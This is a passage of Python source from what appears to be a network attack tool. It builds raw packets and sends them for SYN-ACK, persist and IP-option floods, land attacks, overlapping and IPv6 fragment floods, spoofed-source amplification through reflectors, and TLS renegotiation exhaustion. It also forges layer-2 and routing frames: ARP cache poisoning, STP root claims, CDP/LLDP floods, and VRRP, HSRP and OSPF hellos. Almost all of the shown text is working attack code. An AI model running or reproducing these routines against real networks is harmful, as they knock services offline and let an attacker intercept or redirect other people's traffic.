    p[6:8] = (field & 0xffff).to_bytes(2, "big"); p[8] = ttl; p[9] = protocol; p[12:16] = src; p[16:20] = dst
    p[10:12] = _icmp_checksum(bytes(p[:20])).to_bytes(2, "big"); p[20:] = payload
    return bytes(p)


def _build_ipv4_fragment_set(src, dst, ttl, protocol, ident, upper, frag_size):
    if frag_size < 8 or frag_size % 8 or not 1 <= len(upper) <= 65515: raise ValueError("invalid IPv4 fragment layout")
    frames = []; off = 0
    while off < len(upper):
        end = min(off + frag_size, len(upper)); field = off // 8
        if end < len(upper): field |= 0x2000
        frames.append(_build_ipv4_fragment(src, dst, ident, ttl, protocol, field, upper[off:end])); off += frag_size
        if len(frames) > 8192: raise ValueError("too many IPv4 fragments")
    return frames


def _build_ipv4_overlapping_fragments(src, dst, ttl, protocol, ident, upper, frag_size, overlap, count):
    if overlap <= 0 or overlap >= frag_size or frag_size % 8 or overlap % 8 or count < 2: raise ValueError("invalid overlapping fragment parameters")
    step = frag_size - overlap; want = (count - 1) * step + frag_size
    if len(upper) != want: raise ValueError("upper payload length does not match overlapping layout")
    frames = []
    for i in range(count):
        off = i * step; field = off // 8
        if i < count - 1: field |= 0x2000
        frames.append(_build_ipv4_fragment(src, dst, ident, ttl, protocol, field, upper[off:off + frag_size]))
    return frames


def _build_ipv4_tcp_segment(src, dst, src_port, dst_port, total_len):
    if not 20 <= total_len <= 65515: raise ValueError("TCP segment length must be in 20..65515")
    seg = bytearray(total_len); seg[0:2] = src_port.to_bytes(2, "big"); seg[2:4] = dst_port.to_bytes(2, "big")
    seg[4:8] = secrets.token_bytes(4); seg[12] = 0x50; seg[13] = 0x02; seg[14:16] = (64240).to_bytes(2, "big")
    seg[20:] = b"x" * (total_len - 20)
    pseudo = src + dst + b"\x00\x06" + total_len.to_bytes(2, "big")
    seg[16:18] = _icmp_checksum(pseudo + bytes(seg)).to_bytes(2, "big")
    return bytes(seg)


def _parse_advanced_raw_config(j):
    target = j["target"]; host, p = target.rsplit(":", 1); port = int(p)
    dst = ipaddress.IPv4Address(host).packed; method = j["method"]
    cfg = {"src": None, "ttl": _opt_int(j, "tcp", "ttl", 64), "port": port}
    source = str(_opt(j, "ipv4", "source", "") or "").strip()
    if source: cfg["src"] = ipaddress.IPv4Address(source).packed
    if method == "tcp_synack_flood":
        cfg["window"] = _opt_int(j, "tcp", "window", 64240); cfg["mss"] = _opt_int(j, "tcp", "mss", 1460)
        if not 1 <= cfg["window"] <= 65535: raise ValueError("tcp.window must be in 1..65535")
        if not 0 <= cfg["mss"] <= 65495: raise ValueError("tcp.mss must be in 0..65495")
    elif method == "tcp_persist_flood":
        cfg["window"] = _opt_int(j, "tcp", "window", 0); cfg["payload"] = _opt_int(j, "tcp", "payload_size", 1)
        cfg["persist_ms"] = _opt_int(j, "tcp", "persist_interval_ms", 0)
        if not 0 <= cfg["window"] <= 65535: raise ValueError("tcp.window must be in 0..65535")
        if not 0 <= cfg["payload"] <= 1400: raise ValueError("tcp.payload_size must be in 0..1400")
        if not 0 <= cfg["persist_ms"] <= 60000: raise ValueError("tcp.persist_interval_ms must be in 0..60000")
    elif method == "ip_option_flood":
        cfg["ttl"] = _opt_int(j, "ipv4", "ttl", 64); cfg["option_len"] = _opt_int(j, "ipv4", "option_length", 40)
        cfg["payload"] = _opt_int(j, "ipv4", "payload_size", 64)
        if not 4 <= cfg["option_len"] <= 40 or cfg["option_len"] % 4: raise ValueError("ipv4.option_length must be a multiple of 4 in 4..40")
        if not 0 <= cfg["payload"] <= 1400: raise ValueError("ipv4.payload_size must be in 0..1400")
    elif method == "land_attack":
        cfg["ttl"] = _opt_int(j, "land", "ttl", 64); cfg["window"] = _opt_int(j, "land", "window", 64240)
        lp = _opt_int(j, "land", "port", 0); cfg["land_port"] = lp or port
        if not 1 <= cfg["land_port"] <= 65535: raise ValueError("land.port must be in 1..65535")
        if not 1 <= cfg["window"] <= 65535: raise ValueError("land.window must be in 1..65535")
    else: raise ValueError("unsupported advanced raw method")
    if not 1 <= cfg["ttl"] <= 255: raise ValueError("ttl must be in 1..255")
    return cfg


def _validate_advanced_raw(j):
    _parse_advanced_raw_config(j)


def _ipv4_tcp_checksum(src, dst, seg):
    pseudo = src + dst + b"\x00\x06" + len(seg).to_bytes(2, "big")
    return _icmp_checksum(pseudo + seg)


def _build_tcp_control_segment(src, dst, src_port, dst_port, flags, seq, ack, window, mss, payload):
    if len(src) != 4 or len(dst) != 4 or not (1 <= src_port <= 65535 and 1 <= dst_port <= 65535):
        raise ValueError("invalid TCP segment inputs")
    opt_len = 4 if mss > 0 and flags & 2 else 0
    seg = bytearray(20 + opt_len + len(payload)); seg[0:2] = src_port.to_bytes(2, "big"); seg[2:4] = dst_port.to_bytes(2, "big")
    seg[4:8] = (seq & 0xffffffff).to_bytes(4, "big"); seg[8:12] = (ack & 0xffffffff).to_bytes(4, "big")
    seg[12] = ((20 + opt_len) // 4) << 4; seg[13] = flags; seg[14:16] = window.to_bytes(2, "big")
    if opt_len:
        seg[20:24] = bytes([2, 4, mss >> 8, mss & 255])
    seg[20 + opt_len:] = payload
    seg[16:18] = _ipv4_tcp_checksum(src, dst, bytes(seg)).to_bytes(2, "big")
    return bytes(seg)


def _build_ipv4_with_options(src, dst, ttl, ident, options, upper):
    if len(options) % 4 or len(options) > 40: raise ValueError("invalid IPv4 options")
    ihl = 20 + len(options); total = ihl + len(upper)
    if total > 65535: raise ValueError("IPv4 options packet too large")
    p = bytearray(total); p[0] = 0x40 | (ihl // 4); p[2:4] = total.to_bytes(2, "big"); p[4:6] = (ident & 0xffff).to_bytes(2, "big")
    p[8] = ttl; p[9] = 17; p[12:16] = src; p[16:20] = dst; p[20:ihl] = options
    p[10:12] = _icmp_checksum(bytes(p[:ihl])).to_bytes(2, "big"); p[ihl:] = upper
    return bytes(p)


def _send_advanced_raw(ctx_placeholder, j):
    cfg = _parse_advanced_raw_config(j); method = j["method"]; target = j["target"]; host, p = target.rsplit(":", 1); port = int(p)
    dst = ipaddress.IPv4Address(host).packed; src = cfg["src"]
    if src is None:
        route = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try: route.connect((host, port)); src = ipaddress.IPv4Address(route.getsockname()[0]).packed
        finally: route.close()
    ident = secrets.randbelow(65536); src_port = 1024 + secrets.randbelow(64512)
    if method == "tcp_synack_flood":
        seg = _build_tcp_control_segment(src, dst, src_port, port, 0x12, secrets.randbelow(1 << 32), secrets.randbelow(1 << 32), cfg["window"], cfg["mss"], b"")
        packet = _build_ipv4_raw_packet(src, dst, 6, cfg["ttl"], seg, ident)
    elif method == "tcp_persist_flood":
        seg = _build_tcp_control_segment(src, dst, src_port, port, 0x18, secrets.randbelow(1 << 32), secrets.randbelow(1 << 32), cfg["window"], 0, b"x" * cfg["payload"])
        packet = _build_ipv4_raw_packet(src, dst, 6, cfg["ttl"], seg, ident)
    elif method == "ip_option_flood":
        full = _build_ipv4_udp(src, dst, src_port, port, b"x" * cfg["payload"], ident)
        packet = _build_ipv4_with_options(src, dst, cfg["ttl"], ident, b"\x01" * cfg["option_len"], full[20:])
    elif method == "land_attack":
        seg = _build_tcp_control_segment(dst, dst, cfg["land_port"], cfg["land_port"], 0x02, secrets.randbelow(1 << 32), 0, cfg["window"], 0, b"")
        packet = _build_ipv4_raw_packet(dst, dst, 6, cfg["ttl"], seg, ident)
    else: raise ValueError("unsupported advanced raw method")
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        n = s.sendto(packet, (host, 0))
    finally: s.close()
    if method == "tcp_persist_flood" and cfg["persist_ms"] > 0:
        delay = cfg["persist_ms"] / 1000.0; stop = j.get("stop_event")
        if stop is not None: stop.wait(delay)
        else: time.sleep(delay)
    return n


def _parse_spi_range(text):
    text = str(text or "1-65535").strip()
    parts = text.split("-")
    if len(parts) != 2: raise ValueError("ipsec.spi_range must be MIN-MAX")
    base = 16 if parts[0].strip().lower().startswith("0x") else 10
    try:
        lo = int(parts[0].strip(), base); hi = int(parts[1].strip(), base)
    except ValueError: raise ValueError("invalid ipsec.spi_range")
    if lo < 1 or hi < lo: raise ValueError("ipsec.spi_range requires 1 <= MIN <= MAX")
    if hi - lo > (1 << 32) - 1: hi = lo + (1 << 32) - 1
    return lo, hi


def _ike_transform(typ, ident, key_len=0):
    length = 12 if key_len else 8
    t = bytearray(length); t[0] = 3; t[2:4] = length.to_bytes(2, "big"); t[4] = typ; t[6:8] = ident.to_bytes(2, "big")
    if key_len:
        t[8:10] = (0x800e).to_bytes(2, "big"); t[10:12] = key_len.to_bytes(2, "big")
    return bytes(t)


def _build_ikev2_sa_init(spi, transform):
    if not 1 <= spi <= 0xffffffffffffffff: raise ValueError("initiator SPI must be non-zero uint64")
    name = str(transform or "aes128-sha256").lower()
    if name in ("", "aes128-sha256"): enc_id, key_len, integrity = 12, 128, True
    elif name == "aes256-sha256": enc_id, key_len, integrity = 12, 256, True
    elif name == "chacha20poly1305": enc_id, key_len, integrity = 28, 0, False
    else: raise ValueError("ipsec.transform must be aes128-sha256, aes256-sha256 or chacha20poly1305")
    transforms = bytearray(_ike_transform(1, enc_id, key_len)); count = 1
    if integrity:
        transforms += _ike_transform(3, 12); count += 1
    transforms += _ike_transform(4, 5); count += 1
    transforms[-8] = 0
    proposal = bytearray(12 + len(transforms)); proposal[2:4] = len(proposal).to_bytes(2, "big")
    proposal[4] = 1; proposal[5] = 3; proposal[6] = 4; proposal[7] = count; proposal[8:12] = secrets.token_bytes(4)
    proposal[12:] = transforms
    sa = bytearray(4 + len(proposal)); sa[0] = 34; sa[2:4] = len(sa).to_bytes(2, "big"); sa[4:] = proposal
    ke_len = 4 + 4 + 256; ke = bytearray(ke_len); ke[0] = 40; ke[2:4] = ke_len.to_bytes(2, "big"); ke[4:6] = (14).to_bytes(2, "big")
    key_bytes = bytearray(secrets.token_bytes(256)); key_bytes[0] &= 0x7f
    if key_bytes[0] == 0 and key_bytes[1] == 0: key_bytes[1] = 1
    ke[8:] = key_bytes
    nonce = bytearray(36); nonce[2:4] = (36).to_bytes(2, "big"); nonce[4:] = secrets.token_bytes(32)
    total = 28 + len(sa) + len(ke) + len(nonce); msg = bytearray(total)
    msg[0:8] = spi.to_bytes(8, "big"); msg[16] = 33; msg[17] = 0x20; msg[18] = 34; msg[19] = 0x08; msg[24:28] = total.to_bytes(4, "big")
    off = 28; msg[off:off + len(sa)] = sa; off += len(sa); msg[off:off + len(ke)] = ke; off += len(ke); msg[off:off + len(nonce)] = nonce
    return bytes(msg)


def _build_ipsec_packet(j):
    lo, hi = _parse_spi_range(_opt(j, "ipsec", "spi_range", "1-65535")); spi = lo + secrets.randbelow(hi - lo + 1)
    return _build_ikev2_sa_init(spi, str(_opt(j, "ipsec", "transform", "aes128-sha256") or "aes128-sha256"))


def _validate_ipsec(j):
    _build_ipsec_packet(j)


def _send_ipsec(j):
    msg = _build_ipsec_packet(j); host, port = j["target"].rsplit(":", 1)
    # UDP has no connection state to rebuild per packet. Reuse one socket per
    # worker thread; creating a new ephemeral socket at high PPS exhausts the
    # local port range and produces spurious dial/send timeouts.
    s = getattr(_ipsec_thread_local, "sock", None)
    if s is None:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); _ipsec_thread_local.sock = s
    return s.sendto(msg, (host, int(port)))


def _validate_tls_reneg(j):
    n = _opt_int(j, "tls", "reneg_per_conn", 3)
    hold = _opt_int(j, "tls", "hold_seconds", 0)
    if not 1 <= n <= 100: raise ValueError("tls.reneg_per_conn must be in 1..100")
    if not 0 <= hold <= 300: raise ValueError("tls.hold_seconds must be in 0..300")
    return n, hold


def _send_tls_renegotiation(j):
    if not _tls_reneg_available(): raise RuntimeError("TLS client renegotiation requires pyOpenSSL")
    from OpenSSL import SSL
    n, hold = _validate_tls_reneg(j)
    host, port, _ = _resolve_host(j["target"])
    ctx = SSL.Context(SSL.TLS_CLIENT_METHOD)
    ctx.set_verify(SSL.VERIFY_NONE, lambda *args: True)
    try: ctx.set_max_proto_version(SSL.TLS1_2_VERSION)
    except Exception: pass
    raw = socket.create_connection((host, port), timeout=4)
    conn = SSL.Connection(ctx, raw); performed = 0
    import select
    def handshake():
        deadline = time.time() + 5.0
        while True:
            try:
                conn.do_handshake(); return
            except SSL.WantReadError:
                left = deadline - time.time()
                if left <= 0 or not select.select([raw], [], [], left)[0]: raise TimeoutError("TLS renegotiation read timeout")
            except SSL.WantWriteError:
                left = deadline - time.time()
                if left <= 0 or not select.select([], [raw], [], left)[1]: raise TimeoutError("TLS renegotiation write timeout")
    try:
        conn.set_connect_state(); conn.set_tlsext_host_name(host.encode("ascii", "ignore"))
        handshake()
        for _ in range(n):
            if not conn.renegotiate(): raise RuntimeError("OpenSSL refused client renegotiation")
            handshake(); performed += 1
        if hold > 0:
            delay = float(hold); stop = j.get("stop_event")
            if stop is not None: stop.wait(delay)
            else: time.sleep(delay)
    finally:
        try: conn.shutdown()
        except Exception: pass
        try: conn.close()
        except Exception: raw.close()
    return performed


def _send_ipv4_fragments(j):
    cfg = _parse_ipv4_frag_config(j); target = j["target"]
    host = target.rsplit(":", 1)[0]; port = int(target.rsplit(":", 1)[1])
    dst = ipaddress.IPv4Address(host).packed; src = cfg["src"]
    if src is None:
        route = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            route.connect((host, port)); src = ipaddress.IPv4Address(route.getsockname()[0]).packed
        finally:
            route.close()
    ident = secrets.randbelow(65536); method = j["method"]
    if method == "ip_fragment_flood":
        full = _build_ipv4_udp(src, dst, 1024 + secrets.randbelow(64512), port, b"x" * (cfg["total"] - 8), ident)
        frames = _build_ipv4_fragment_set(src, dst, cfg["ttl"], 17, ident, full[20:], cfg["frag_size"])
    elif method == "tcp_frag_overlap":
        seg = _build_ipv4_tcp_segment(src, dst, 1024 + secrets.randbelow(64512), port, cfg["total"])
        frames = _build_ipv4_overlapping_fragments(src, dst, cfg["ttl"], 6, ident, seg, cfg["frag_size"], cfg["overlap"], cfg["frag_count"])
    elif method == "icmp_fragment":
        icmp = bytearray(cfg["total"]); icmp[0] = 8; icmp[4:8] = secrets.token_bytes(4); icmp[8:] = b"x" * (cfg["total"] - 8)
        icmp[2:4] = _icmp_checksum(bytes(icmp)).to_bytes(2, "big")
        frames = _build_ipv4_fragment_set(src, dst, cfg["ttl"], 1, ident, bytes(icmp), cfg["frag_size"])
    else:
        raise ValueError("unsupported IPv4 fragmentation method")
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW); sent = total = 0
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        for frame in frames:
            s.sendto(frame, (host, 0)); sent += 1; total += len(frame)
    finally:
        s.close()
    return sent, total


def _send_ipv6_full(j):
    cfg = _ipv6_full_config(j)
    target = j["target"]
    host = target[1:target.find("]")] if target.startswith("[") else target.rsplit(":", 1)[0]
    port = int(target.rsplit(":", 1)[1])
    dst = ipaddress.IPv6Address(host).packed
    src = cfg["src"]
    if src is None:
        route = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        try:
            route.connect((host, port)); selected = route.getsockname()[0]
        finally:
            route.close()
        src = ipaddress.IPv6Address(selected).packed
    src_port = 1024 + secrets.randbelow(64512)
    if j["method"] == "ipv6_fragment_flood":
        frames = _build_ipv6_fragment_set(src, dst, src_port, port, cfg)
    else:
        frames = [_build_ipv6_extension_chain(src, dst, src_port, port, cfg)]
    s = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sent = total = 0
    try:
        s.setsockopt(socket.IPPROTO_IPV6, _IPV6_HDRINCL, 1)
        for frame in frames:
            s.sendto(frame, (host, 0)); sent += 1; total += len(frame)
    finally:
        s.close()
    return sent, total


def _send_amplification(j):
    payload = _build_amp_payload(j)
    idx = int(j.get("sent", 0)) % len(j["reflectors"])
    host, p = j["reflectors"][idx].rsplit(":", 1); port = int(p)
    dst = socket.inet_aton(host); src_port = 1024 + secrets.randbelow(64512)
    pkt = _build_ipv4_udp(_pick_spoof_source(j), dst, src_port, port, payload, secrets.randbelow(65536))
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    try:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        return s.sendto(pkt, (host, 0))
    finally:
        s.close()


def _parse_mac(text):
    parts = str(text or "").strip().split(":")
    if len(parts) != 6 or any(len(p) != 2 for p in parts):
        raise ValueError("invalid Ethernet MAC")
    try:
        return bytes(int(p, 16) for p in parts)
    except ValueError:
        raise ValueError("invalid Ethernet MAC")


def _mac_opt(j, section, key):
    text = str(_opt(j, section, key, "") or "").strip()
    return _parse_mac(text) if text else None


def _random_mac():
    b = bytearray(secrets.token_bytes(6)); b[0] = (b[0] | 0x02) & 0xfe
    if not any(b): b[5] = 1
    return bytes(b)


def _pad60(frame):
    return frame if len(frame) >= 60 else frame + b"\x00" * (60 - len(frame))


def _iface_mac(iface):
    text = open("/sys/class/net/%s/address" % iface, "r", encoding="ascii").read().strip()
    return _parse_mac(text)


def _iface_ipv4(iface):
    # SIOCGIFADDR; kept lazy so importing this module on non-Linux works.
    import fcntl
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        req = struct.pack("256s", iface.encode("ascii")[:15])
        res = fcntl.ioctl(s.fileno(), 0x8915, req)
        return res[20:24]
    finally:
        s.close()


def _build_arp_frame(src, dst, target, spa, tpa, op):
    if len(src) != 6 or len(dst) != 6 or len(spa) != 4 or len(tpa) != 4 or op not in (1, 2):
        raise ValueError("invalid ARP frame inputs")
    frame = bytearray(42)
    frame[0:6] = dst; frame[6:12] = src; frame[12:14] = (0x0806).to_bytes(2, "big")
    arp = memoryview(frame)[14:]
    arp[0:2] = b"\x00\x01"; arp[2:4] = b"\x08\x00"; arp[4] = 6; arp[5] = 4; arp[6:8] = op.to_bytes(2, "big")
    arp[8:14] = src; arp[14:18] = spa
    if op == 2:
        arp[18:24] = target if len(target) == 6 else dst
    arp[24:28] = tpa
    return bytes(_pad60(frame))


def _build_dhcp_frame(client_mac, xid):
    if len(client_mac) != 6: raise ValueError("invalid DHCP client MAC")
    p = bytearray(300); p[0], p[1], p[2] = 1, 1, 6
    p[4:8] = (xid & 0xffffffff).to_bytes(4, "big"); p[10:12] = b"\x80\x00"; p[28:34] = client_mac
    p[236:240] = b"\x63\x82\x53\x63"
    opts = bytearray([53, 1, 1, 61, 7, 1, 0, 0, 0, 0, 0, 0, 0, 55, 3, 1, 3, 6, 255]); opts[6:12] = client_mac
    p[240:240 + len(opts)] = opts
    ip = _build_ipv4_udp(b"\x00\x00\x00\x00", b"\xff\xff\xff\xff", 68, 67, bytes(p), xid & 0xffff)
    return b"\xff" * 6 + client_mac + (0x0800).to_bytes(2, "big") + ip


def _build_stp_frame(src, root, root_priority, bridge_priority):
    if len(src) != 6 or len(root) != 6: raise ValueError("invalid STP MAC")
    if any(v < 0 or v > 61440 or v % 4096 for v in (root_priority, bridge_priority)):
        raise ValueError("STP priorities must be multiples of 4096 in 0..61440")
    b = bytearray(35)
    b[5:7] = root_priority.to_bytes(2, "big"); b[7:13] = root
    b[17:19] = bridge_priority.to_bytes(2, "big"); b[19:25] = src
    b[25:27] = (0x8001).to_bytes(2, "big"); b[29:31] = (20 * 256).to_bytes(2, "big")
    b[31:33] = (2 * 256).to_bytes(2, "big"); b[33:35] = (15 * 256).to_bytes(2, "big")
    payload = b"\x42\x42\x03" + bytes(b)
    frame = bytearray(14 + len(payload)); frame[0:6] = bytes.fromhex("0180c2000000"); frame[6:12] = src
    frame[12:14] = len(payload).to_bytes(2, "big"); frame[14:] = payload
    return bytes(_pad60(frame))


def _lldp_tlv(typ, value):
    if len(value) > 511: raise ValueError("LLDP TLV too long")
    return (((typ << 9) | len(value)) & 0xffff).to_bytes(2, "big") + value


def _build_lldp_frame(src, chassis_id, port_id, system_name, ttl):
    if len(src) != 6: raise ValueError("invalid LLDP source MAC")
    if not 1 <= ttl <= 65535: raise ValueError("lldp.ttl must be in 1..65535")
    if not chassis_id:
        chassis = _lldp_tlv(1, b"\x04" + src)
    else:
        try: chassis = _lldp_tlv(1, b"\x04" + _parse_mac(chassis_id))
        except ValueError: chassis = _lldp_tlv(1, b"\x07" + chassis_id.encode()[:255])
    port = (port_id or "RainCough").encode()[:255]
    body = chassis + _lldp_tlv(2, b"\x05" + port) + _lldp_tlv(3, ttl.to_bytes(2, "big"))
    if system_name: body += _lldp_tlv(5, system_name.encode()[:255])
    body += _lldp_tlv(0, b"")
    frame = bytearray(14 + len(body)); frame[0:6] = bytes.fromhex("0180c2" + "00000e"); frame[6:12] = src
    frame[12:14] = (0x88cc).to_bytes(2, "big"); frame[14:] = body
    return bytes(_pad60(frame))


def _cdp_tlv(typ, value):
    length = 4 + len(value)
    if length > 65535: raise ValueError("CDP TLV too long")
    return typ.to_bytes(2, "big") + length.to_bytes(2, "big") + value


def _build_cdp_frame(src, device_id, port_id, software_version, platform, ttl, capabilities):
    if len(src) != 6: raise ValueError("CDP requires a 6-byte source MAC")
    if not 1 <= ttl <= 255: raise ValueError("cdp.ttl must be in 1..255")
    if not 0 <= capabilities <= 0xffffffff: raise ValueError("cdp.capabilities must be in 0..4294967295")
    for name, value in (("device_id", device_id), ("port_id", port_id), ("software_version", software_version), ("platform", platform)):
        raw = str(value).encode()
        if not 1 <= len(raw) <= 255: raise ValueError("cdp.%s must contain 1..255 bytes" % name)
    cdp = bytearray([2, ttl, 0, 0])
    cdp += _cdp_tlv(0x0001, device_id.encode()) + _cdp_tlv(0x0003, port_id.encode())
    cdp += _cdp_tlv(0x0004, (capabilities & 0xffffffff).to_bytes(4, "big"))
    cdp += _cdp_tlv(0x0005, software_version.encode()) + _cdp_tlv(0x0006, platform.encode())
    cdp[2:4] = _icmp_checksum(bytes(cdp)).to_bytes(2, "big")
    llc_snap = b"\xaa\xaa\x03\x00\x00\x0c\x20\x00"
    payload = llc_snap + bytes(cdp)
    if len(payload) > 65535: raise ValueError("CDP 802.3 payload too large")
    frame = bytearray(14 + len(payload)); frame[0:6] = bytes.fromhex("01000ccccccc"); frame[6:12] = src
    frame[12:14] = len(payload).to_bytes(2, "big"); frame[14:] = payload
    return bytes(_pad60(frame))


def _build_ipv4_raw_packet(src, dst, protocol, ttl, payload, ident):
    if len(src) != 4 or len(dst) != 4 or 20 + len(payload) > 65535:
        raise ValueError("invalid IPv4 packet inputs")
    ip = bytearray(20); ip[0] = 0x45; ip[2:4] = (20 + len(payload)).to_bytes(2, "big")
    ip[4:6] = (ident & 0xffff).to_bytes(2, "big"); ip[8] = ttl; ip[9] = protocol
    ip[12:16] = src; ip[16:20] = dst; ip[10:12] = _icmp_checksum(bytes(ip)).to_bytes(2, "big")
    return bytes(ip) + payload


def _ethernet_ipv4_frame(dst_mac, src_mac, ip_packet):
    if len(dst_mac) != 6 or len(src_mac) != 6 or len(ip_packet) < 20:
        raise ValueError("invalid Ethernet/IPv4 frame inputs")
    return bytes(_pad60(dst_mac + src_mac + b"\x08\x00" + ip_packet))


def _vrrp_virtual_mac(vrid): return bytes.fromhex("00005e0001") + bytes([vrid & 255])
def _hsrp_virtual_mac(group): return bytes.fromhex("00000c07ac") + bytes([group & 255])


def _build_vrrp_frame(eth_src, src_ip, vrid, priority, interval, addrs, auth):
    if len(eth_src) != 6 or len(src_ip) != 4: raise ValueError("invalid VRRP Ethernet/IPv4 inputs")
    if not 1 <= vrid <= 255 or not 1 <= len(addrs) <= 255: raise ValueError("invalid VRRP vrid/address count")
    if not 1 <= interval <= 255 or not 0 <= priority <= 255: raise ValueError("invalid VRRP priority/interval")
    auth_bytes = str(auth or "").encode()
    if len(auth_bytes) > 8: raise ValueError("VRRP simple auth password must be at most 8 bytes")
    auth_type = 1 if auth_bytes else 0
    # VRRPv2 always carries the 8-octet Authentication Data field (zero-filled
    # for auth type 0).
    v = bytearray(8 + 4 * len(addrs) + 8)
    v[0] = 0x21; v[1] = vrid; v[2] = priority; v[3] = len(addrs); v[4] = auth_type; v[5] = interval
    for i, addr in enumerate(addrs):
        a = ipaddress.IPv4Address(addr).packed if isinstance(addr, str) else bytes(addr)
        if len(a) != 4: raise ValueError("VRRP address must be IPv4")
        v[8 + i * 4:12 + i * 4] = a
    if auth_bytes: v[-8:-8 + len(auth_bytes)] = auth_bytes
    v[6:8] = _icmp_checksum(bytes(v)).to_bytes(2, "big")
    ip = _build_ipv4_raw_packet(src_ip, bytes([224, 0, 0, 18]), 112, 255, bytes(v), secrets.randbelow(65536))
    return _ethernet_ipv4_frame(_vrrp_virtual_mac(vrid), eth_src, ip), bytes(v)


def _build_hsrp_frame(eth_src, src_ip, virtual_ip, group, opcode, state, hello_time, hold_time, priority, auth):
    if len(eth_src) != 6 or len(src_ip) != 4 or len(virtual_ip) != 4: raise ValueError("invalid HSRP Ethernet/IPv4 inputs")
    if not 1 <= group <= 255 or not 0 <= opcode <= 2 or state not in (0, 1, 2, 4, 8, 16): raise ValueError("invalid HSRP group/opcode/state")
    if not 1 <= hello_time <= 255 or not 1 <= hold_time <= 255 or not 0 <= priority <= 255: raise ValueError("invalid HSRP times/priority")
    auth_bytes = str(auth or "").encode()
    if len(auth_bytes) > 8: raise ValueError("HSRP auth password must be at most 8 bytes")
    h = bytearray(20); h[0] = 0; h[1] = opcode; h[2] = state; h[3] = hello_time; h[4] = hold_time; h[5] = priority; h[6] = group; h[7] = 0
    h[8:8 + len(auth_bytes)] = auth_bytes; h[16:20] = virtual_ip
    ip = bytearray(_build_ipv4_udp(src_ip, bytes([224, 0, 0, 2]), 1985, 1985, bytes(h), secrets.randbelow(65536)))
    ip[8] = 1; ip[10:12] = b"\x00\x00"; ip[10:12] = _icmp_checksum(bytes(ip[:20])).to_bytes(2, "big")
    return _ethernet_ipv4_frame(_hsrp_virtual_mac(group), eth_src, bytes(ip)), bytes(h)


def _build_ospf_hello_frame(eth_src, src_ip, router_id, area_id, mask, dr, bdr, hello_interval, dead_interval, priority, neighbors):
    if len(eth_src) != 6 or len(src_ip) != 4: raise ValueError("invalid OSPF Ethernet/IPv4 inputs")
    if len(router_id) != 4 or len(area_id) != 4 or len(mask) != 4 or len(dr) != 4 or len(bdr) != 4: raise ValueError("OSPF addresses/mask must be IPv4")
    if not 1 <= hello_interval <= 65535 or not 1 <= dead_interval <= 65535 or not 0 <= priority <= 255: raise ValueError("invalid OSPF intervals/priority")
    if len(neighbors) > 64: raise ValueError("OSPF neighbor list supports at most 64 entries")
    h = bytearray(44 + 4 * len(neighbors)); h[0] = 2; h[1] = 1; h[2:4] = len(h).to_bytes(2, "big")
    h[4:8] = router_id; h[8:12] = area_id; h[24:28] = mask; h[28:30] = hello_interval.to_bytes(2, "big")
    h[30] = 0x02; h[31] = priority; h[32:36] = dead_interval.to_bytes(4, "big"); h[36:40] = dr; h[40:44] = bdr
    for i, n in enumerate(neighbors):
        if len(n) != 4: raise ValueError("OSPF neighbor must be IPv4")
        h[44 + i * 4:48 + i * 4] = n
    h[12:14] = _icmp_checksum(bytes(h)).to_bytes(2, "big")
    ip = _build_ipv4_raw_packet(src_ip, bytes([224, 0, 0, 5]), 89, 1, bytes(h), secrets.randbelow(65536))
    return _ethernet_ipv4_frame(bytes.fromhex("01005e000005"), eth_src, ip), bytes(h)


def _validate_l2(j):
    iface = str(_opt(j, "l2", "interface", "") or "").strip()
    if not iface or len(iface) > 15 or any(c in iface for c in "/\\ \t\r\n"):
        raise ValueError("l2.interface is required (Linux interface name, max 15 chars)")
    host = j["target"].rsplit(":", 1)[0]
    ipaddress.IPv4Address(host)
    for section, key in (("l2", "src_mac"), ("l2", "dst_mac"), ("arp", "sender_mac"), ("arp", "spoof_mac"), ("dhcp", "client_mac"), ("stp", "root_mac")):
        _mac_opt(j, section, key)
    sender_ip = str(_opt(j, "arp", "sender_ip", "") or "").strip()
    if sender_ip: ipaddress.IPv4Address(sender_ip)
    op = str(_opt(j, "arp", "op", "request") or "request").lower().strip()
    if op not in ("request", "reply", "1", "2"): raise ValueError("arp.op must be request or reply")
    if j["method"] == "stp_bpdu_flood":
        for key in ("root_priority", "bridge_priority"):
            try: v = int(_opt(j, "stp", key, 32768))
            except (TypeError, ValueError): raise ValueError("invalid stp.%s" % key)
            if v < 0 or v > 61440 or v % 4096: raise ValueError("STP priorities must be multiples of 4096 in 0..61440")
    if j["method"] == "lldp_flood":
        ttl = _opt_int(j, "lldp", "ttl", 120)
        if not 1 <= ttl <= 65535: raise ValueError("lldp.ttl must be in 1..65535")
    if j["method"] == "arp_cache_poison":
        gateway_text = str(_opt(j, "arp", "gateway_ip", "") or "").strip()
        if not gateway_text: raise ValueError("arp.gateway_ip is required and must be IPv4")
        gateway = ipaddress.IPv4Address(gateway_text)
        victim_text = str(_opt(j, "arp", "victim_ip", "") or "").strip()
        victim = ipaddress.IPv4Address(victim_text) if victim_text else ipaddress.IPv4Address(host)
        if gateway == victim: raise ValueError("ARP poison gateway_ip and victim_ip must differ")
        if _mac_opt(j, "l2", "dst_mac") is None: raise ValueError("arp_cache_poison requires l2.dst_mac (victim Ethernet MAC)")
    if j["method"] == "cdp_flood":
        ttl = _opt_int(j, "cdp", "ttl", 180)
        if not 1 <= ttl <= 255: raise ValueError("cdp.ttl must be in 1..255")
        caps = _opt_int(j, "cdp", "capabilities", 8)
        if not 0 <= caps <= 0xffffffff: raise ValueError("cdp.capabilities must be in 0..4294967295")
        for key, default in (("device_id", "RainCough"), ("port_id", "RainCough"), ("software_version", "RainCough CDP 1.0"), ("platform", "RainCough")):
            raw = str(_opt(j, "cdp", key, default) or default).encode()
